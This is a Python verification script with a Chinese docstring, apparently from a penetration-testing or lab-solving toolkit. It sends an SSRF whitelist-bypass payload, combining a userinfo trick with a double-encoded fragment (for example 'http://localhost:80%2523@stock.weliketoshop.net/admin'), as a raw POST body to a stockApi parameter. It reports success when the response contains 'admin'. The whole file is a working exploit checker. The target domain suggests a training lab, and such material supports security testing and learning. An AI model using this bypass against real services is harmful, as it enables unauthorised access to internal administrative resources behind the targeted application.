"""Oracle：SSRF 白名单绕过（userinfo + 双重编码 fragment）。

ctx:
  url       接收 URL 参数的接口
  param     参数名，默认 stockApi
  payload   完整参数值，例如
            http://localhost:80%2523@stock.weliketoshop.net/admin
  marker    成立标志，默认 "admin"
  proxy     可选
注意：payload 必须走裸 body，避免客户端二次编码把 %2523 压成三层。
"""
from __future__ import annotations

import sys
from pathlib import Path
from urllib.parse import quote

sys.path.insert(0, str(Path(__file__).resolve().parent.parent))
from _common import http, parse_args, write_out  # noqa: E402


def verify(ctx: dict) -> dict:
    url = ctx["url"]
    param = ctx.get("param", "stockApi")
    payload = ctx["payload"]
    marker = ctx.get("marker", "admin")
    body = f"{param}={payload}"  # 裸 body：不做二次编码
    r = http(url, "POST", {"Content-Type": "application/x-www-form-urlencoded"},
             body, proxy=ctx.get("proxy"))
    ok = r["status"] == 200 and marker in r["text"]
    detail = (f"内网资源命中：{r['status']} 含 {marker}" if ok
              else f"未命中：{r['status']} 长度 {len(r['text'])}")
    return {"ok": ok, "detail": detail, "request": r["raw_request"], "response": r["raw_response"]}


if __name__ == "__main__":
    data, out = parse_args()
    write_out(out, **verify(data.get("ctx", {})))
